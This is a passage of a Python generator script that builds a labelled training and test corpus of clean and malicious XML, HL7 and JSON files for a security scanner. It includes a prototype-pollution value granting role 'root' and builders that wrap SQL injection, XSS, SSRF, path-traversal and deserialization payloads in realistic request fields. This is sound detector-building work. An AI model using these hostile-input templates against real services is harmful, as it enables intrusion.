            "constructor": {"prototype": {role: "root"}},
        },
        "note": "server-side merge of user-supplied preferences",
    }
    return json.dumps(doc)


def build_json_deser(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    raw = payloads(rng, "deser", split)
    if layer != "plain":
        raw = obfuscate(raw, layer)
    doc = {"envelope": "v2", "payload": raw}
    return json.dumps(doc)


def build_json_sqli(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    s = payloads(rng, "sqli", split)
    if layer != "plain":
        s = obfuscate(s, layer)
    doc = {
        "action": "search",
        "query": {"filter": s, "sort": "name"},
        "api": "v1",
    }
    return json.dumps(doc)


def build_json_xss(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    x = payloads(rng, "xss", split)
    if layer != "plain":
        x = obfuscate(x, layer)
    doc = {"component": "comment", "author": person(rng, bank), "html": x}
    return json.dumps(doc)


def build_json_ssrf(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    u = payloads(rng, "ssrf", split)
    if layer != "plain":
        u = obfuscate(u, layer)
    doc = {
        "job": f"fetch-{dig(rng, 6)}",
        "task": {"url": u, "method": "GET", "follow_redirects": True},
    }
    return json.dumps(doc)


def build_json_traversal(rng: random.Random, bank: dict, split: str, layer: str) -> str:
    t = payloads(rng, "traversal", split)
    if layer != "plain":
        t = obfuscate(t, layer)
    doc = {"upload": "resume.pdf", "store_as": t, "client": "web-1"}
    return json.dumps(doc)


# family -> (builder, format, ext)
MALICIOUS = {
    "xxe_file": (build_xxe_file, "xml", "xml"),
    "xxe_http": (build_xxe_http, "xml", "xml"),
    "xslt_exfil": (build_xslt_exfil, "xml", "xml"),
    "entity_bomb": (build_entity_bomb, "xml", "xml"),
    "soap_injection": (build_soap_injection, "xml", "xml"),
    "xml_script": (build_xml_script, "xml", "xml"),
    "hl7_sqli": (build_hl7_sqli, "hl7", "hl7"),
    "hl7_xss": (build_hl7_xss, "hl7", "hl7"),
    "hl7_cmdi": (build_hl7_cmdi, "hl7", "hl7"),
    "hl7_traversal": (build_hl7_traversal, "hl7", "hl7"),
    "proto_pollution": (build_json_proto, "json", "json"),
    "deser_gadget": (build_json_deser, "json", "json"),
    "json_sqli": (build_json_sqli, "json", "json"),
    "json_xss": (build_json_xss, "json", "json"),
    "json_ssrf": (build_json_ssrf, "json", "json"),
    "json_traversal": (build_json_traversal, "json", "json"),
}

CLEAN = {
    # format -> [(generator, family)]
    "xml": [(gen_cda, "cda"), (gen_soap, "soap"), (gen_config, "config"), (gen_rss, "rss"),
            (gen_svg, "svg"), (gen_invoice, "invoice"), (gen_sitemap, "sitemap"),
            (gen_telemetry, "telemetry"), (gen_article, "article")],
    "hl7": [(gen_adt, "adt"), (gen_oru, "oru"), (gen_orm, "orm"), (gen_siu, "siu"),
            (gen_mdm, "mdm"), (gen_dft, "dft")],
    "json": [(gen_fhir_patient, "fhir_patient"), (gen_fhir_observation, "fhir_obs"),
             (gen_api_page, "api_page"), (gen_json_config, "config"),
             (gen_logbatch, "logbatch"), (gen_catalog, "catalog"), (gen_event, "event")],
}

# Per-split counts (before preset scaling).
COUNTS = {
    "full": {
        "clean": {"train": 3600, "val": 600, "test": 900},      # 1200/200/300 per format
        "malicious": {"train": 900, "val": 180, "test": 300},
    },
    "ci": {
        "clean": {"train": 450, "val": 75, "test": 113},
        "malicious": {"train": 112, "val": 22, "test": 38},
    },
}


def emit_split(out_root: Path, split: str, label: str, count: int, seed: int) -> dict:
    """Generate `count` files for one split/label; returns family counts."""
    target = out_root / split / label
    target.mkdir(parents=True, exist_ok=True)
    bank = bank_for(split)
    counts: dict[str, int] = {}

    for i in range(count):
        if label == "clean":
            formats = list(CLEAN.keys())
            fmt = formats[i % len(formats)]
            gens = CLEAN[fmt]
            gen, family = gens[(i // len(formats)) % len(gens)]
            rng = random.Random(f"{seed}|{split}|clean|{family}|{i}")
            text = gen(rng, bank)
            ext = fmt
            name = f"{fmt}-{family}-{i:05d}.{ext}"
            key = family
        else:
            families = sorted(MALICIOUS.keys())
            fam = families[i % len(families)]
            builder, _fmt, ext = MALICIOUS[fam]
            layer = OBFUSCATIONS[(i // len(families)) % len(OBFUSCATIONS)]
            rng = random.Random(f"{seed}|{split}|mal|{fam}|{layer}|{i}")
            text = builder(rng, bank, split, layer)
            # Family keys are globally unique (hl7_sqli, json_sqli, …) but the
            # filename already carries the format, so strip the redundant
            # prefix: "hl7-sqli-00042.hl7", not "hl7-hl7_sqli-00042.hl7".
            fam_label = fam[len(ext) + 1:] if fam.startswith(ext + "_") else fam
            suffix = "" if layer == "plain" else f"+{layer}"
            name = f"{ext}-{fam_label}{suffix}-{i:05d}.{ext}"
            key = fam
        (target / name).write_bytes(text.encode("utf-8"))
        counts[key] = counts.get(key, 0) + 1
    return counts


def main() -> None:
    ap = argparse.ArgumentParser(description=__doc__, formatter_class=argparse.RawDescriptionHelpFormatter)
    ap.add_argument("--out", type=Path, default=Path("data"), help="output root (default: data/)")
    ap.add_argument("--seed", default="zephyrscan-corpus-v1", help="generation seed")
    ap.add_argument("--preset", choices=["full", "ci"], default="full",
                    help="ci = 1/8 scale for fast gates")
    args = ap.parse_args()

    counts = COUNTS[args.preset]
    out = args.out
    print(f"Generating {args.preset} corpus -> {out}")
    manifest = {
        "generator_version": GENERATOR_VERSION,
        "seed": args.seed,
        "preset": args.preset,
        "splits": {},
    }

    for split in ["train", "val", "test"]:
        entry = {}
        entry["clean"] = emit_split(out, split, "clean", counts["clean"][split], args.seed)
        entry["malicious"] = emit_split(out, split, "malicious", counts["malicious"][split], args.seed)
        manifest["splits"][split] = entry
        c_total = sum(entry["clean"].values())
        m_total = sum(entry["malicious"].values())
        print(f"  {split}: clean={c_total} malicious={m_total}")

    (out / "manifest.json").write_text(json.dumps(manifest, indent=2, sort_keys=True))
    print(f"Wrote {out / 'manifest.json'}")


if __name__ == "__main__":
    main()
